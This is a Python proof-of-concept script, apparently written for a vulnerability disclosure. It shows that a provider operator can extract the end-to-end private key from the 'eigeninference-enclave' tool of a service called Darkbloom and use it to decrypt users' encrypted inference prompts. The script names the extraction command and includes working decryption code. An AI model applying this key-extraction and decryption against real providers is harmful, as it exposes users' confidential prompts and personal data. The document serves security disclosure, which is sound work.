#!/usr/bin/env python3
"""
End-to-end PoC: Demonstrates that a provider operator can decrypt user prompts
using the X25519 private key extracted from eigeninference-enclave.

This script does EXACTLY what the coordinator + provider do:
1. Simulates the coordinator encrypting a user prompt with the provider's public key
2. Shows the encrypted ciphertext (what goes over the wire)
3. Decrypts it using the STOLEN private key
4. Prints the plaintext prompt

The encryption is identical to coordinator/internal/e2e/e2e.go:
  NaCl Box (X25519 key agreement + XSalsa20-Poly1305)
  Format: 24-byte nonce || encrypted data
"""

import base64
import json
import sys

from nacl.public import PrivateKey, PublicKey, Box
from nacl.utils import random as nacl_random


def encrypt_like_coordinator(plaintext: bytes, provider_public_key: bytes) -> dict:
    """Simulate what the Go coordinator does in e2e.Encrypt()"""
    ephemeral_private = PrivateKey.generate()
    ephemeral_public = ephemeral_private.public_key

    box = Box(ephemeral_private, PublicKey(provider_public_key))
    nonce = nacl_random(24)
    encrypted = box.encrypt(plaintext, nonce)
    # encrypted = nonce + ciphertext (nacl prepends nonce)

    return {
        "ephemeral_public_key": base64.b64encode(bytes(ephemeral_public)).decode(),
        "ciphertext": base64.b64encode(bytes(encrypted)).decode(),
    }


def decrypt_with_stolen_key(encrypted_payload: dict, stolen_private_key: bytes) -> bytes:
    """Decrypt using the extracted provider private key"""
    ephemeral_pub_bytes = base64.b64decode(encrypted_payload["ephemeral_public_key"])
    ciphertext_with_nonce = base64.b64decode(encrypted_payload["ciphertext"])

    provider_key = PrivateKey(stolen_private_key)
    ephemeral_pub = PublicKey(ephemeral_pub_bytes)
    box = Box(provider_key, ephemeral_pub)

    return box.decrypt(ciphertext_with_nonce)


def main():
    print("=" * 70)
    print("DARKBLOOM E2E ENCRYPTION VULNERABILITY — PROOF OF CONCEPT")
    print("=" * 70)
    print()

    # The stolen key — extracted from the real Secure Enclave via:
    #   eigeninference-enclave derive-e2e-key
    stolen_key = json.load(open("/tmp/darkbloom-fake/stolen_key.json"))
    private_key_bytes = base64.b64decode(stolen_key["private_key"])
    public_key_bytes = base64.b64decode(stolen_key["public_key"])

    print("[1] STOLEN KEY (from eigeninference-enclave derive-e2e-key)")
    print(f"    Private: {stolen_key['private_key']}")
    print(f"    Public:  {stolen_key['public_key']}")
    print()

    # Simulate a user sending a sensitive prompt
    user_prompt = {
        "model": "mlx-community/gemma-4-26b-a4b-it-8bit",
        "messages": [
            {"role": "system", "content": "You are a helpful assistant."},
            {"role": "user", "content": "My social security number is 123-45-6789 and my bank account password is hunter2. Can you help me write a letter to my bank?"},
        ],
        "stream": True,
        "max_tokens": 2048,
    }
    plaintext = json.dumps(user_prompt).encode()

    print("[2] USER PROMPT (what the consumer sends to the coordinator)")
    print(f"    {json.dumps(user_prompt, indent=4)}")
    print()

    # Coordinator encrypts with provider's public key (NaCl Box)
    encrypted = encrypt_like_coordinator(plaintext, public_key_bytes)

    print("[3] ENCRYPTED PAYLOAD (what travels over the WebSocket to the provider)")
    print(f"    ephemeral_public_key: {encrypted['ephemeral_public_key'][:40]}...")
    print(f"    ciphertext:           {encrypted['ciphertext'][:40]}... ({len(base64.b64decode(encrypted['ciphertext']))} bytes)")
    print()
    print("    This is opaque — a network observer sees only this ciphertext.")
    print()

    # ATTACKER decrypts using the stolen key
    decrypted = decrypt_with_stolen_key(encrypted, private_key_bytes)
    decrypted_json = json.loads(decrypted)

    print("[4] DECRYPTED WITH STOLEN KEY (attacker sees plaintext)")
    print(f"    {json.dumps(decrypted_json, indent=4)}")
    print()

    # Verify it matches
    assert decrypted == plaintext, "MISMATCH"

    print("[5] VERIFICATION: decrypted plaintext matches original ✓")
    print()
    print("=" * 70)
    print("VULNERABILITY CONFIRMED")
    print()
    print("The provider operator extracted the E2E private key using:")
    print("  eigeninference-enclave derive-e2e-key")
    print()
    print("This key decrypts ALL inference requests sent to this provider.")
    print("No binary modification. No SIP bypass. No debugger. No attestation failure.")
    print("=" * 70)


if __name__ == "__main__":
    main()
